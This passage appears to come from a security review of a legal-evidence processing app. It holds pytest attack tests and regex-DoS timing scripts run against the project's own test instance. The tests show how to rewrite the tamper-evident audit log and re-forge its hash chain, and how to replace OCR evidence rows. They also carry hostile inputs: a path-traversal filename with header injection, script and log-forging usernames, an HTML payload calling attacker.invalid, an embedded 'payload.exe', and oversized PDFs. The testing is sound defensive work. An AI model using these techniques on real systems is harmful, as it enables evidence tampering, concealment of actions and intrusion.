    codes = {p: a.get(p).status_code for p in (f"/cases/{B['case']['id']}", f"/books/{B['book']['id']}", f"/books/{B['book']['id']}/file",
                                               f"/books/{B['book']['id']}/spans", f"/cases/{B['case']['id']}/facts/statement",
                                               f"/cases/{B['case']['id']}/export/not-supplied.pdf", f"/cases/{B['case']['id']}/search?q=page")}
    codes["PUT status"] = a.send("PUT", f"/reports/{B['report']['id']}/status/M05", json={"status": "NA"}).status_code
    codes["POST span"] = a.post(f"/books/{B['book']['id']}/spans", json={"code": "M01", "start_page": 1, "end_page": 1}).status_code
    codes["supp upload for B report"] = a.post(f"/cases/{w['A']['case']['id']}/books/supplementary", files=pdf(["zz " * 30]),
                                                data={"for_charge_sheet_id": str(B["report"]["id"]), "received_on": "2003-01-01"}).status_code
    print("\n[control] rev1 against case B:", codes)
    assert all(v in (404, 422) for v in codes.values())


# ------------------------------------------------------------------ 4. integrity controls at database level
def test_audit_log_can_be_rewritten_by_the_app_role(app: Any, engine: Engine) -> None:
    s = Session(app, "rev1")
    s.post("/cases", json={"label": "SYNTHETIC-AUD"})
    with engine.begin() as c:
        who = c.exec_driver_sql("SELECT current_user, (SELECT rolsuper FROM pg_roles WHERE rolname = current_user), "
                                "(SELECT tableowner FROM pg_tables WHERE schemaname='alip' AND tablename='audit_log')").one()
        print("\n[audit] app role / superuser / table owner:", tuple(who))
        target = c.exec_driver_sql("SELECT id FROM alip.audit_log WHERE action = 'case.create'").scalar()
        c.exec_driver_sql("ALTER TABLE alip.audit_log DISABLE TRIGGER audit_log_no_change")
        c.exec_driver_sql("UPDATE alip.audit_log SET actor = 'rev2' WHERE id = %s", (target,))
        # recompute the unkeyed chain from that row on, exactly as the view does
        ids = [r[0] for r in c.exec_driver_sql("SELECT id FROM alip.audit_log WHERE id >= %s ORDER BY id", (target,))]
        for i in ids:
            c.exec_driver_sql("""
                UPDATE alip.audit_log a SET prev_hash = p.h, row_hash = encode(sha256(convert_to(
                  coalesce(p.h,'') || '|' || a.at::text || '|' || a.actor || '|' || a.action || '|' || a.entity || '|' || coalesce(a.entity_id,'') || '|' ||
                  coalesce(a.case_id::text,'') || '|' || coalesce(a.before::text,'') || '|' || coalesce(a.after::text,''), 'UTF8')), 'hex')
                FROM (SELECT (SELECT row_hash FROM alip.audit_log x WHERE x.id < %s ORDER BY x.id DESC LIMIT 1) AS h) p WHERE a.id = %s""", (i, i))
        c.exec_driver_sql("ALTER TABLE alip.audit_log ENABLE TRIGGER audit_log_no_change")
    admin = Session(app, "admin1")
    v = admin.get("/admin/audit/verify").json()
    row = [r for r in admin.get("/admin/audit?action=case.create").json()["items"]]
    print("[audit] after rewrite, /admin/audit/verify says:", v, "| case.create now attributed to:", row[0]["actor"])
    assert v["intact"] is True and row[0]["actor"] == "rev2"


def test_audit_chain_depends_on_session_timezone(app: Any, engine: Engine) -> None:
    Session(app, "rev1").post("/cases", json={"label": "SYNTHETIC-TZ"})
    with engine.begin() as c:
        tz = c.exec_driver_sql("SHOW TimeZone").scalar()
        before = c.exec_driver_sql("SELECT count(*) FROM alip.check_audit_chain_broken").scalar()
        c.exec_driver_sql("SET LOCAL TimeZone = 'Pacific/Auckland'" if "Auckland" not in tz else "SET LOCAL TimeZone = 'UTC'")
        after = c.exec_driver_sql("SELECT count(*) FROM alip.check_audit_chain_broken").scalar()
        total = c.exec_driver_sql("SELECT count(*) FROM alip.audit_log").scalar()
    print(f"\n[audit tz] server TimeZone={tz}: broken={before}; same rows, session TimeZone changed: broken={after} of {total}")
    assert before == 0 and after == total


def test_evidence_rows_can_be_replaced_at_db_level(app: Any, engine: Engine) -> None:
    s = Session(app, "rev1")
    case = s.post("/cases", json={"label": "SYNTHETIC-EV"}).json()
    book = s.post(f"/cases/{case['id']}/books", files=pdf(synth.BUNDLE_PAGES)).json()
    runner.run_pending()
    out = {}
    with engine.begin() as c:
        o = c.exec_driver_sql("SELECT o.id, o.page_id, o.engine FROM alip.page_ocr o JOIN alip.page p ON p.id=o.page_id WHERE p.book_id=%s LIMIT 1", (book["id"],)).one()
        try:
            with c.begin_nested():
                c.exec_driver_sql("UPDATE alip.page_ocr SET text = 'forged' WHERE id = %s", (o[0],))
            out["update text"] = "ALLOWED"
        except Exception as e:
            out["update text"] = "refused: " + str(e).split("\n")[0][:70]
        with c.begin_nested():
            n = c.exec_driver_sql("UPDATE alip.page_ocr SET words_json = '[{\"t\":\"forged\"}]', avg_confidence = 99 WHERE id = %s", (o[0],)).rowcount
        out["update words_json/confidence"] = f"ALLOWED ({n} row)"
        try:
            with c.begin_nested():
                c.exec_driver_sql("DELETE FROM alip.ocr_disagreement WHERE page_id = %s", (o[1],))
                c.exec_driver_sql("DELETE FROM alip.page_ocr WHERE id = %s", (o[0],))
                c.exec_driver_sql("INSERT INTO alip.page_ocr (page_id, engine, text) VALUES (%s, %s, 'forged reading')", (o[1], o[2]))
            out["delete + insert reading"] = "ALLOWED"
        except Exception as e:
            out["delete + insert reading"] = "refused: " + str(e).split("\n")[0][:90]
        for col, val in (("received_on", "1999-01-01"), ("size_bytes", 1), ("uploaded_by", "someone-else"), ("uploaded_at", "1999-01-01")):
            try:
                with c.begin_nested():
                    c.exec_driver_sql(f"UPDATE alip.book SET {col} = %s WHERE id = %s", (val, book["id"]))
                out[f"book.{col}"] = "ALLOWED"
            except Exception as e:
                out[f"book.{col}"] = "refused: " + str(e).split("\n")[0][:70]
        try:
            with c.begin_nested():
                c.exec_driver_sql("UPDATE alip.book SET sha256 = repeat('0',64) WHERE id = %s", (book["id"],))
            out["book.sha256"] = "ALLOWED"
        except Exception as e:
            out["book.sha256"] = "refused: " + str(e).split("\n")[0][:70]
        try:
            with c.begin_nested():
                c.exec_driver_sql("UPDATE alip.segment_span SET confirmed_by = 'System:rule', confirmed_at = now() WHERE book_id = %s", (book["id"],))
            out["span confirmed_by 'System:rule' (capital S)"] = "ALLOWED"
        except Exception as e:
            out["span confirmed_by 'System:rule'"] = "refused: " + str(e).split("\n")[0][:70]
        try:
            with c.begin_nested():
                c.exec_driver_sql("UPDATE alip.segment_span SET confirmed_by = 'pipeline', confirmed_at = now() WHERE book_id = %s", (book["id"],))
            out["span confirmed_by 'pipeline' (no such user)"] = "ALLOWED"
        except Exception as e:
            out["span confirmed_by 'pipeline'"] = "refused: " + str(e).split("\n")[0][:70]
        c.rollback()
    print()
    for k, v in out.items():
        print(f"[db integrity] {k}: {v}")


def test_finished_book_can_still_be_changed(app: Any, engine: Engine) -> None:
    s = Session(app, "rev1")
    case = s.post("/cases", json={"label": "SYNTHETIC-FIN"}).json()
    book = s.post(f"/cases/{case['id']}/books", files=pdf(["only page of a synthetic supplementary paper " * 4])).json()
    span = s.post(f"/books/{book['id']}/spans", json={"code": "X01", "start_page": 1, "end_page": 1})
    fin = s.post(f"/books/{book['id']}/finish")
    print("\n[finish gate] span:", span.status_code, "| finish ->", fin.status_code, fin.text[:200])
    if fin.status_code != 200:
        pytest.skip("could not reach the finished state with this fixture")
    rej = s.post(f"/spans/{span.json()['id']}/reject", json={"reason": "after finish"})
    cov = s.get(f"/books/{book['id']}/coverage").json()
    state = s.get(f"/books/{book['id']}").json()["state"]
    print("[finish gate] reject the only span AFTER finish ->", rej.status_code, "| book state:", state, "| coverage:", {k: cov[k] for k in cov if k != "pages"})
    assert rej.status_code == 200 and state == "finished"


# ------------------------------------------------------------------ 5. information leakage
def test_job_traceback_is_shown_to_a_reader(app: Any, engine: Engine) -> None:
    rev, admin = Session(app, "rev1"), Session(app, "admin1")
    case = rev.post("/cases", json={"label": "SYNTHETIC-JOB"}).json()
    book = rev.post(f"/cases/{case['id']}/books", files=pdf(["a synthetic page " * 10])).json()
    with unit_of_work("t") as c:
        rid = c.exec_driver_sql("SELECT id FROM alip.app_user WHERE username='read1'").scalar()
        c.exec_driver_sql("INSERT INTO alip.case_member (case_id, user_id, added_by) VALUES (%s,%s,'t')", (case["id"], rid))
        # make the stored original unreadable so the ingest stage fails the way a damaged file would
    import os
    import stat

    from app.core import storage
    p = storage.original_path(case["id"], book["sha256"])
    os.chmod(p, stat.S_IWRITE | stat.S_IREAD)
    p.write_bytes(b"%PDF-1.4 damaged after upload")
    print("\n[job] run:", runner.run_pending(limit=1))
    reader = Session(app, "read1")
    view = reader.get(f"/jobs/{book['job_id']}").json()
    ev = [e for e in view["events"] if e["level"] == "failed"]
    tb = ev[0]["stats"].get("traceback", "") if ev else ""
    print("[job] last_error shown to reader:", (view.get("last_error") or "")[:200])
    print("[job] traceback tail shown to reader:", tb[-400:].replace("\n", " | "))
    assert "Traceback" in tb and ("site-packages" in tb or "app" in tb)


def test_db_error_text_reaches_the_client(app: Any) -> None:
    s = Session(app, "rev1")
    case = s.post("/cases", json={"label": "SYNTHETIC-ERR"}).json()
    book = s.post(f"/cases/{case['id']}/books", files=pdf(["a synthetic page " * 10])).json()
    span = s.post(f"/books/{book['id']}/spans", json={"code": "M01", "start_page": 1, "end_page": 1}).json()
    r1 = s.post(f"/cases/{case['id']}/facts/statement", json={"span_id": span["id"], "page_ref": 1, "value_as_written": "x", "values": {"maker_person_id": "abc"}})
    r2 = s.post(f"/cases/{case['id']}/reports", json={"book_id": book["id"], "start_page": 1, "end_page": 1, "label": "zz", "fir_no": "1/01", "report_type": "nonsense"})
    r3 = s.post("/cases", json={"label": "nul\u0000byte"})
    print("\n[errors] bad value type ->", r1.status_code, r1.text[:260])
    print("[errors] bad report_type ->", r2.status_code, r2.text[:260])
    print("[errors] NUL byte in label ->", r3.status_code, r3.text[:200])


def test_docx_export_breaks_on_control_character(app: Any) -> None:
    s = Session(app, "rev1")
    r = s.post("/cases", json={"label": "SYNTHETIC\u0001CTRL"})
    print("\n[export] case with U+0001 in label ->", r.status_code)
    cid = r.json()["id"]
    d, p = s.get(f"/cases/{cid}/export/not-supplied.docx"), s.get(f"/cases/{cid}/export/not-supplied.pdf")
    print("[export] docx ->", d.status_code, d.text[:120] if d.status_code != 200 else f"{len(d.content)} bytes", "| pdf ->", p.status_code)
    assert d.status_code == 500


def test_export_html_injection_is_escaped(app: Any) -> None:
    s = Session(app, "rev1")
    cid = s.post("/cases", json={"label": "SYN <img src=http://attacker.invalid/x.png><b>BOLD</b>"}).json()["id"]
    p = s.get(f"/cases/{cid}/export/not-supplied.pdf")
    with pymupdf.open(stream=p.content, filetype="pdf") as doc:
        text = doc[0].get_text()
        imgs = doc[0].get_images()
    print("\n[export pdf] disposition:", p.headers.get("content-disposition"), "| markup shown literally:", "<img src=" in text, "| images:", len(imgs))
    assert "<img src=" in text and not imgs


# ------------------------------------------------------------------ 6. sessions, password change gate, reader side effects
def test_must_change_password_gate_and_same_password(app: Any) -> None:
    s = Session(app, "newbie")
    codes = {p: s.get(p).status_code for p in ("/cases", "/segment-codes", "/law/sections", "/facts/tables", "/auth/me")}
    codes["POST /cases"] = s.post("/cases", json={"label": "SYNTHETIC-N"}).status_code
    same = s.post("/auth/change-password", json={"current_password": PW, "new_password": PW})
    print("\n[must_change] before change:", codes, "| 'change' to the SAME password ->", same.status_code, same.text[:80])
    s2 = Session(app, "newbie")
    print("[must_change] after that, GET /cases ->", s2.get("/cases").status_code, "| must_change flag:", s2.get("/auth/me").json()["user"]["must_change_password"])
    assert same.status_code == 200 and s2.get("/cases").status_code == 200


def test_cookie_flags_and_session_reuse(app: Any) -> None:
    c = TestClient(app, base_url="https://testserver")
    r = c.post(f"{API}/auth/login", json={"username": "rev1", "password": PW})
    print("\n[cookie] set-cookie (env=test, cookie_secure default):", r.headers.get_list("set-cookie"))
    tok = c.cookies.get("alip_session")
    r2 = c.post(f"{API}/auth/login", json={"username": "rev1", "password": PW})
    with unit_of_work("t") as conn:
        live = conn.exec_driver_sql("SELECT count(*) FROM alip.app_session WHERE revoked_at IS NULL").scalar()
    print("[session] second login: token rotated:", tok != c.cookies.get("alip_session"), "| live sessions for one user now:", live, r2.status_code)


def test_reader_get_writes_audit_rows(app: Any) -> None:
    rev = Session(app, "rev1")
    case = rev.post("/cases", json={"label": "SYNTHETIC-RD"}).json()
    with unit_of_work("t") as c:
        rid = c.exec_driver_sql("SELECT id FROM alip.app_user WHERE username='read1'").scalar()
        c.exec_driver_sql("INSERT INTO alip.case_member (case_id, user_id, added_by) VALUES (%s,%s,'t')", (case["id"], rid))
    reader = Session(app, "read1")
    for _ in range(5):
        assert reader.http.get(f"{API}/cases/{case['id']}/export/not-supplied.pdf").status_code == 200   # plain GET, no CSRF header
    with unit_of_work("t") as c:
        n = c.exec_driver_sql("SELECT count(*), max(ip) FROM alip.audit_log WHERE action='export.not_supplied' AND actor='read1'").one()
        m = c.exec_driver_sql("SELECT count(*) FROM alip.audit_log WHERE ip IS NULL AND action NOT LIKE 'auth.%%'").scalar()
    print(f"\n[reader] 5 plain GETs by a reader wrote {n[0]} audit rows (ip recorded: {n[1]}); audit rows without ip overall: {m}")


def test_failed_login_actor_is_attacker_text(app: Any) -> None:
    anon = Session(app)
    anon.http.post(f"{API}/auth/login", json={"username": "admin1|auth.login|app_user|1", "password": "zzzzzzzzzzzzzzzz"})
    anon.http.post(f"{API}/auth/login", json={"username": "<script>alert(1)</script>", "password": "zzzzzzzzzzzzzzzz"})
    r = anon.http.post(f"{API}/auth/login", json={"username": "nul\u0000", "password": "zzzzzzzzzzzzzzzz"})
    with unit_of_work("t") as c:
        actors = [x[0] for x in c.exec_driver_sql("SELECT actor FROM alip.audit_log WHERE action='auth.login_failed' ORDER BY id")]
    print("\n[audit actor] rows written by anonymous requests:", actors, "| NUL-byte username ->", r.status_code, r.text[:100])


# ------------------------------------------------------------------ 7. hostile upload
def test_huge_page_pdf_is_accepted(app: Any) -> None:
    doc = pymupdf.open()
    doc.new_page(width=14400, height=14400)
    data = doc.tobytes()
    s = Session(app, "rev1")
    case = s.post("/cases", json={"label": "SYNTHETIC-BIG"}).json()
    r = s.post(f"/cases/{case['id']}/books", files={"file": ("big.pdf", io.BytesIO(data), "application/pdf")})
    px = int(14400 / 72 * 300)
    print(f"\n[upload] {len(data)} byte PDF with one 14400x14400 pt page ->", r.status_code,
          f"| at 300 DPI the worker asks for {px}x{px} px RGB = {px * px * 3 / 1e9:.1f} GB (plus PNG encode)")
    assert r.status_code == 201


def test_pdf_with_js_and_embedded_file_roundtrip(app: Any) -> None:
    doc = pymupdf.open()
    page = doc.new_page()
    page.insert_text((72, 72), "synthetic page with enough words to count as a text layer for the test")
    doc.embfile_add("payload.exe", b"MZ synthetic not real", filename="payload.exe")
    try:
        doc.scripts = None
    except Exception:
        pass
    data = doc.tobytes()
    s = Session(app, "rev1")
    case = s.post("/cases", json={"label": "SYNTHETIC-JS"}).json()
    r = s.post(f"/cases/{case['id']}/books", files={"file": ("../../etc/passwd\r\nX-Injected: 1.pdf", io.BytesIO(data), "application/pdf")})
    f = s.get(f"/books/{r.json()['id']}/file")
    print("\n[upload] embedded file accepted ->", r.status_code, "| stored name:", repr(r.json()["file_name"]), "| storage_path:", r.json()["storage_path"])
    print("[download] headers:", {k: f.headers.get(k) for k in ("content-type", "content-disposition", "x-content-type-options", "content-security-policy", "cache-control")})
```

### `secreview_attacks2.py`

```python
"""Second batch of attack attempts (throw-away). Same fixtures as secreview_attacks.py."""
from __future__ import annotations

import io
from typing import Any

from secreview_attacks import API, PW, Session, app, pdf  # noqa: F401  (app is the fixture)


def test_anonymous_multipart_is_spooled_before_the_401(app: Any, monkeypatch: Any) -> None:
    from starlette import formparsers

    seen = {"bytes": 0, "files": 0}
    real = formparsers.MultiPartParser.on_part_data

    def spy(self: Any, data: bytes, start: int, end: int) -> None:
        seen["bytes"] += end - start
        return real(self, data, start, end)

    monkeypatch.setattr(formparsers.MultiPartParser, "on_part_data", spy)
    anon = Session(app)
    r = anon.http.post(f"{API}/cases/1/books", files={"file": ("x.pdf", io.BytesIO(b"A" * (20 * 1024 * 1024)), "application/pdf")})
    print(f"\n[multipart before auth] anonymous upload answered {r.status_code}; bytes the server parsed and spooled first: {seen['bytes']:,}")
    print("[multipart] spool threshold / limits:", formparsers.MultiPartParser.spool_max_size, getattr(formparsers.MultiPartParser, "max_part_size", None))
    assert r.status_code == 401 and seen["bytes"] >= 20 * 1024 * 1024


def test_docs_and_openapi_are_public_outside_prod(app: Any) -> None:
    anon = Session(app)
    d, o = anon.get("/docs"), anon.get("/openapi.json")
    print("\n[docs] env != prod: GET /api/v1/docs ->", d.status_code, "| /api/v1/openapi.json ->", o.status_code, f"({len(o.content)} bytes, {len(o.json().get('paths', {}))} paths)")
    print("[docs] CSP on the docs page:", d.headers.get("content-security-policy"))


def test_cors_and_forwarded_for(app: Any, monkeypatch: Any) -> None:
    anon = Session(app)
    pre = anon.http.options(f"{API}/cases", headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "POST"})
    ok = anon.http.options(f"{API}/cases", headers={"Origin": "http://localhost:5173", "Access-Control-Request-Method": "POST"})
    print("\n[cors] evil origin preflight ->", pre.status_code, pre.headers.get("access-control-allow-origin"),
          "| configured origin ->", ok.status_code, ok.headers.get("access-control-allow-origin"), ok.headers.get("access-control-allow-credentials"))
    from app import config
    from app.api.deps import client_ip

    class R:
        def __init__(self, h: dict[str, str]) -> None:
            self.headers, self.client = h, type("C", (), {"host": "172.18.0.5"})()

    out = {}
    for hops in ("0", "1", "2"):
        monkeypatch.setenv("ALIP_TRUSTED_PROXY_COUNT", hops)
        config.get_settings.cache_clear()
        out[hops] = (client_ip(R({"x-forwarded-for": "6.6.6.6"})), client_ip(R({"x-forwarded-for": "9.9.9.9, 6.6.6.6"})), client_ip(R({})))  # type: ignore[arg-type]
    config.get_settings.cache_clear()
    print("[xff] trusted hops -> (one value, two values, none):", out)


def test_login_rate_limit_shared_when_hops_is_zero(app: Any) -> None:
    """With ALIP_TRUSTED_PROXY_COUNT=0 behind nginx every client has nginx's address: 10 bad logins block everyone."""
    a, b = Session(app), Session(app)
    codes = [a.http.post(f"{API}/auth/login", json={"username": "ghost", "password": "zzzzzzzzzzzzzzz"}, headers={"X-Forwarded-For": "1.1.1.1"}).status_code for _ in range(11)]
    other = b.http.post(f"{API}/auth/login", json={"username": "rev1", "password": PW}, headers={"X-Forwarded-For": "2.2.2.2"})
    print("\n[rate] 11 anonymous failures:", codes, "| a different client with the right password then gets:", other.status_code, other.text[:80])


def test_db_error_text_reaches_the_client(app: Any) -> None:
    s = Session(app, "rev1")
    case = s.post("/cases", json={"label": "SYNTHETIC-ERR"}).json()
    book = s.post(f"/cases/{case['id']}/books", files=pdf(["a synthetic page " * 10])).json()
    span = s.post(f"/books/{book['id']}/spans", json={"code": "X01", "start_page": 1, "end_page": 1})
    print("\n[errors] span ->", span.status_code, span.text[:200])
    r0 = s.post(f"/books/{book['id']}/spans", json={"code": "M01", "start_page": 1, "end_page": 1})
    print("[errors] M01 span without a report ->", r0.status_code, r0.text[:300])
    r1 = s.post(f"/cases/{case['id']}/facts/statement", json={"span_id": span.json()["id"], "page_ref": 1, "value_as_written": "x", "values": {"maker_person_id": "abc"}})
    r2 = s.post(f"/cases/{case['id']}/reports", json={"book_id": book["id"], "start_page": 1, "end_page": 1, "label": "zz", "fir_no": "1/01", "report_type": "nonsense"})
    r3 = s.post("/cases", json={"label": "nul\u0000byte"})
    r4 = s.send("PUT", "/reports/1/status/M05", json={"status": "TENTH"})
    print("[errors] bad value type ->", r1.status_code, r1.text[:300])
    print("[errors] bad report_type ->", r2.status_code, r2.text[:300])
    print("[errors] NUL byte in label ->", r3.status_code, r3.text[:200])
    print("[errors] unknown status ->", r4.status_code, r4.text[:300])


def test_password_policy(app: Any) -> None:
    from app.core.security import _hasher, password_problems

    print("\n[password] argon2 parameters:", {k: getattr(_hasher, k) for k in ("time_cost", "memory_cost", "parallelism", "hash_len", "salt_len")}, _hasher.type)
    for pw in ("password1234", "Qwerty123456", "aaaaaabbbbbb", "abcdef123456"):
        print(f"[password] {pw!r}: problems = {password_problems(pw, 'rev1')}")
```

### `redos_one.py` (one pattern, one size, one process; driven by a shell loop with `timeout 20`)

```python
import sys, time
sys.path.insert(0, ".")
from app.pipeline import s1_ingest, s4_index
from app.pipeline.common import lines_of
cases = {
  "s1_ingest._ALONE   '-' + tab*n + 'x'": (s1_ingest._ALONE, lambda n: "-" + "\t" * n + "x", "match"),
  "s1_ingest._ALONE   '- ' * n + 'x'": (s1_ingest._ALONE, lambda n: "- " * n + "x", "match"),
  "s1_ingest._AT_EDGE 'a' + ('  b')*n": (s1_ingest._AT_EDGE, lambda n: "a" + "  b" * n, "match"),
  "s4_index._ROW      '1 ' + 'a '*n": (s4_index._ROW, lambda n: "1 " + "a " * n + "x", "match"),
  "s4_index._ROW      '1 a' + ' '*n + 'x'": (s4_index._ROW, lambda n: "1 abc" + " " * n + "x", "match"),
  "s4_index._ROW      '1 a' + '. '*n + 'x'": (s4_index._ROW, lambda n: "1 abc" + ". " * n + "x", "match"),
  "s4_index._ROW_NO_PAGE '1. a' + ' '*n": (s4_index._ROW_NO_PAGE, lambda n: "1. a" + "b " * n, "match"),
}
which = sys.argv[1]
p, make, how = cases[which]
n = int(sys.argv[2])
s = make(n)
assert lines_of(s) == [s], "the line survives lines_of() unchanged"
a = time.perf_counter(); getattr(p, how)(s); print(f"{which:45} n={n:<6} line length {len(s):<6} {time.perf_counter() - a:8.3f} s", flush=True)
```

### `redos_probe.py` (supplies `patterns()`; its own sweep was killed at 540 s without output)

```python
"""Time every regular expression that runs on page text against adversarial lines (throw-away).
Run from backend/:  .venv\\Scripts\\python.exe <this file>
Each probe runs in a child process with a hard timeout, so a catastrophic pattern cannot hang the run."""
from __future__ import annotations

import multiprocessing as mp
import re
import sys
import time

sys.path.insert(0, ".")

UNITS = [" ", "-", ".", "- ", ". ", "1", "1 ", "1/", "1 / ", "a", "a ", "a  ", "a   ", "\t", "I-", "I - ", "(1)", "|", "| ", '"', "page ", "no ",
         "cr ", "c.r.", ", 123", " and 123", "1,", "a.", "a/", "a-", "x   y", "1. a ", ":", "sr", "copy "]
TAILS = ["", "!", "x", " x", "9", "\u0001"]
HEADS = ["", "1 ", "1. ", "page ", "cheque no ", "sr no ", "statement of ", "fir no ", "charge sheet no ", "rs. ", "a   b", '"', "label \"", "report no "]


def patterns() -> list[tuple[str, re.Pattern[str], str]]:
    from app.domain import identifiers, text, values
    from app.pipeline import s1_ingest, s4_index, s5_boundaries, s8_extract, s9_seizure
    from app.pipeline.ocr import align
    from app.rag import chunking

    out: list[tuple[str, re.Pattern[str], str]] = []
    for mod in (identifiers, text, values, s1_ingest, s4_index, s5_boundaries, s8_extract, s9_seizure, align, chunking):
        for name, obj in vars(mod).items():
            if isinstance(obj, re.Pattern):
                out.append((f"{mod.__name__.split('.')[-1]}.{name}", obj, "search"))
            elif isinstance(obj, list | tuple) and obj and isinstance(obj[0], tuple) and any(isinstance(x, re.Pattern) for x in obj[0]):
                for item in obj:
                    for x in item:
                        if isinstance(x, re.Pattern):
                            out.append((f"{mod.__name__.split('.')[-1]}.{name}[{item[0]}]", x, "search"))
    inline = {
        "s8_extract:275 statement of": re.compile(r"statement of\s+(?:the\s+)?(?:accused\s+)?(.+?)(?:\s+recorded|\s+under|\s+dated|[,.]|$)", re.IGNORECASE),
        "s8_extract:145 number-only line": re.compile(r"[\s\-–—.:|()\[\]]*[0-9०-९૦-૯]{1,4}[\s\-–—.:|()\[\]]*\Z"),
        "s8_extract:312 crime no": re.compile(r"(?:c\.?\s*r\.?|crime)\s*no\.?\s*[.:\-]*\s*([I\-– ]*[0-9]{1,5}\s*/\s*[0-9]{2,4})", re.IGNORECASE),
        "s8_extract:328 receipt": re.compile(r"(?:receipt|g\.?\s*p\.?)\s*(?:no\.?)?\s*[.:\-]*\s*([0-9]{1,5}\s*/\s*[0-9]{2,4})", re.IGNORECASE),
        "s8_extract:121 split": re.compile(r"\s{3,}|\t"),
        "identifiers:78 tail": re.compile(r"((?:\s*(?:,|and|&|व)\s*[0-9०-९૦-૯]{3,})+)"),
        "identifiers:74": re.compile(r",\s|\s+and\s+|\s+व\s+"),
        "text:26 ws": re.compile(r"\s+"),
        "retrieval:48 quoted": re.compile(r'["“]([^"”]{3,80})["”]'),
    }
    out += [(k, v, "search") for k, v in inline.items()]
    return out


def _run(pat: str, flags: int, s: str, q: mp.Queue) -> None:  # type: ignore[type-arg]
    p = re.compile(pat, flags)
    t = time.perf_counter()
    p.search(s)
    for _ in p.finditer(s):
        pass
    q.put(time.perf_counter() - t)


def timed(p: re.Pattern[str], s: str, limit: float = 6.0) -> float:
    t = time.perf_counter()
    p.search(s)
    quick = time.perf_counter() - t
    return quick


def main() -> None:
    pats = patterns()
    print(f"{len(pats)} patterns")
    worst: list[tuple[float, str, str, int, float]] = []
    for name, p, _ in pats:
        best = (0.0, "", 0, 0.0)
        for head in HEADS:
            for unit in UNITS:
                for tail in TAILS:
                    n1 = 1500
                    s1 = head + unit * (n1 // len(unit)) + tail
                    t1 = timed(p, s1)
                    if t1 < 0.004:
                        continue
                    s2 = head + unit * (2 * n1 // len(unit)) + tail
                    t2 = timed(p, s2)
                    growth = t2 / t1 if t1 else 0
                    if t2 > best[0]:
                        best = (t2, repr(head) + " + " + repr(unit) + "*n + " + repr(tail), 2 * n1, growth)
        if best[0] > 0.01:
            worst.append((best[0], name, best[1], best[2], best[3]))
            print(f"SLOW {name}: {best[0]:.3f}s on {best[2]} chars ({best[1]}), x{best[3]:.1f} when the length doubles")
    print("--- extrapolation for one 100 000-character line (growth^log2(100000/3000))")
    import math
    for t, name, shape, n, g in sorted(worst, reverse=True):
        k = math.log2(max(g, 1.01))
        est = t * (100000 / n) ** k
        print(f"{name:45} order ~n^{k:.1f}  3000 chars {t:.3f}s  -> 100k chars ~{est:,.0f}s   shape {shape}")


if __name__ == "__main__":
    main()
```

### `redos_final.py` (size-doubling sweep; killed at 170 s after its first result)

```python
"""Bounded probe: for each pattern, find the worst input shape at a small size, then double the size until one
search takes more than 1.5 s. Prints the growth order measured on the last doubling."""
import math, sys, time
sys.path.insert(0, "."); sys.path.insert(0, sys.argv[1])
from redos_probe import patterns
UNITS = [" ", "-", ".", "1", "1 ", "a ", "a   ", "\t", "I-", ". ", "1/", ", 123", "| ", "_", "x   y"]
HEADS = ["", "1. ", "1 ", "a   b", "statement of ", "cheque no ", "sr no ", "fir no ", "charge sheet no ", "page "]
TAILS = ["", "x", "!"]
def t(p, s):
    a = time.perf_counter(); p.search(s); return time.perf_counter() - a
skip = set(sys.argv[2:])
for name, p, _ in patterns():
    if name in skip: continue
    worst = (0.0, None)
    for h in HEADS:
        for u in UNITS:
            for tl in TAILS:
                d = t(p, h + u * (120 // len(u)) + tl)
                if d > worst[0]: worst = (d, (h, u, tl))
    if worst[0] < 0.0004: continue
    h, u, tl = worst[1]; n, prev = 120, worst[0]; k = 0.0
    while prev < 1.5 and n < 64000:
        n *= 2; cur = t(p, h + u * (n // len(u)) + tl); k = math.log2(cur / prev) if prev > 0 else 0; prev = cur
    est = prev * (100000 / n) ** max(k, 1)
    print(f"SLOW {name:40} {n:>6} chars: {prev:6.2f}s  order ~n^{k:.1f}  -> one 100 000-char line ~{est:,.0f}s   input {h!r}+{u!r}*n+{tl!r}", flush=True)
print("probe finished", flush=True)
```

### Inline timings (item 4 and the end-to-end PDF check of item 5)

```python
from app.pipeline.ocr.engines import Word, read_pdftext
from app.pipeline.ocr.align import compare_readings
from app.pipeline.s1_ingest import read_printed_number
from app.pipeline.common import lines_of
import pymupdf, time

for n in (2000, 4000, 8000):                      # all words of both readings on one text line
    a = [Word(str(i), 90, 0.1, 0.5, 0.01, 0.01) for i in range(n)]
    b = [Word(str(i + 1), 90, 0.5, 0.5, 0.01, 0.01) for i in range(n)]
    t = time.perf_counter(); c = compare_readings(a, b); print(n, time.perf_counter() - t, len(c.disagreements))

for n in (5000, 10000, 20000):
    t = time.perf_counter(); read_printed_number("-" * n + "x"); print(n, time.perf_counter() - t)

for n in (150, 250, 350):                         # a real PDF text layer; the font is a system TrueType file
    doc = pymupdf.open(); page = doc.new_page()
    page.insert_text((20, 40), "(" + chr(0x2003) * n + "x", fontname="F0", fontfile="C:/Windows/Fonts/arial.ttf", fontsize=1)
    page.insert_text((20, 80), "synthetic filler words so that the page counts as having a text layer", fontname="helv", fontsize=8)
    doc = pymupdf.open(stream=doc.tobytes(deflate=True), filetype="pdf")
    r = read_pdftext(doc[0], None, "eng")
    t = time.perf_counter(); read_printed_number(r.text); print(n, len(lines_of(r.text)[0]), time.perf_counter() - t)
```
